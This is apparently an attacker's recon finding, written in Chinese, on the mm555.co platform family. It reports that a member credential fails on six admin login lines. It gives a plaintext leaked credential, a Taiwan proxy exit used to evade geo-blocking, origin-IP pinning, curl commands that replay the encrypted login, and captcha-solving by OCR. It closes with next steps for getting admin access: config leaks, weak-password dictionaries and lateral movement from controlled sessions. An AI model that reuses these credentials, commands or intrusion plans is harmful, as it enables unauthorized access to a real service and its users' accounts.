# 负面情报：会员账号跨线复用到 admin 线路 — 已证否

## 结论
mm555.co 白标盘族中，**用户线会员账号 ≠ admin 线账号**，各线路账号库不共享。拿任一租户的有效会员凭据去打无 IP 白名单的 admin 线路 /Member/AjaxLogin，只会得到 `{"State":-1,"Msg":"用户名或密码不正确!"}`（HTTP 200 / 49B）。不要再走「跨线共享账号库」这条路。附带：该错误响应不区分「账号不存在」与「密码错」，会员账号无法用作 admin 线用户名枚举探针。

## 前置条件
1. 出口：CliProxy TW 网关（curl -x http://<user>:<pass>@us2.cliproxy.io:3010，region-TW）
2. admin 线登录协议：登录页 textarea#pubkey 存 RSA 公钥（PKCS1_v1_5 加密密码，base64 提交）+ GET /Free/VCode 取 90x38 四位验证码 JPEG（先 GET 存 cookie jar 保持会话，再 pytesseract OCR）
3. 一组已知有效会员凭据（本例 mp555/As123123q1）
4. 线路定位：curl --resolve <vhost>:443:216.250.97.6 钉源站

## 复现（每线两发，零字典）
```
# 1) 取验证码（保持会话）
curl -s -x http://<CliProxyTW> --resolve <vhost>.mm555.co:443:216.250.97.6 \
  -c jar.txt "https://<vhost>.mm555.co/Free/VCode?_=$RANDOM" -o vcode.jpg
# OCR → 4 位数字

# 2) 提交会员凭据
curl -s -x http://<CliProxyTW> --resolve <vhost>.mm555.co:443:216.250.97.6 \
  -b jar.txt -X POST "https://<vhost>.mm555.co/Member/AjaxLogin" \
  -H "X-Requested-With: XMLHttpRequest" \
  --data "account=mp555&password=<RSA_PKCS1_v1_5_b64>&code=<OCR>&mfacode="
# => {"State":-1,"Msg":"用户名或密码不正确!"}  (200/49B)
```

## 判据（为什么成立）
- 错误码顺序 = 验证码 → IP 白名单 → 口令。State:-1（口令层文案）说明已过验证码校验且该线无 IP 白名单拦截，失败发生在账号/口令校验层
- 同一凭据在用户线登录成功（State=1），在 6 条 admin 线全部 State:-1 → mp555 在 admin 线账号域不存在
- 6 线同判（69920297-wuh5 / 58232659-ruj / 45660744-ruj / 10612844-gn / 82398698-gn / 14283245-wsm8），单线偶发可排除
- 与 finding 3016（两线账号体系分离）互证

## 失败时常见原因（如果连 State:-1 都拿不到）
- 验证码 OCR 错 → 会先返回 State=5 验证码错误，不是本判定
- 线路有 IP 白名单 → 返回 1007 类 IP 拦截，先换出口/换线路
- 未先 GET /Free/VCode 建立 cookie 会话 → 验证码不认
- 走了错误出口地区（如 US）→ geo 封 403/11566B

## 后续建议
admin 线凭据需另寻：配置泄露、admin 弱口令字典、或从已控用户线会话横向。会员凭据复用路线到此为止。